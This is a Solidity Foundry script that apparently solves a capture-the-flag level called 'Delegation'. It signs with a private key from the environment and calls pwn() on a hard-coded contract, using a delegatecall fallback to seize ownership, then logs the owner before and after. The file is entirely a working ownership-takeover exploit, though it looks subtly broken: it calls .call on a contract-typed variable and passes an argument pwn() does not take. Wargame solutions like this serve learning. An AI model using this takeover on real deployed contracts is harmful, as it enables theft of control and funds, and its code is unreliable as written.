// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Delegation} from "z_levels/Delegation.sol";
import {Script} from "forge-std/Script.sol";
import {console} from "forge-std/console.sol";

contract DelegationScript is Script{

    Delegation public delegation = Delegation(0x73379d8B82Fda494ee59555f333DF7D44483fD58);

    function run() external{
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        console.log("Inital Owner: ",delegation.owner());
        delegation.call(abi.encodeWithSignature("pwn()", msg.sender));
        console.log("New Owner: ",delegation.owner());
        vm.stopBroadcast();
    }
}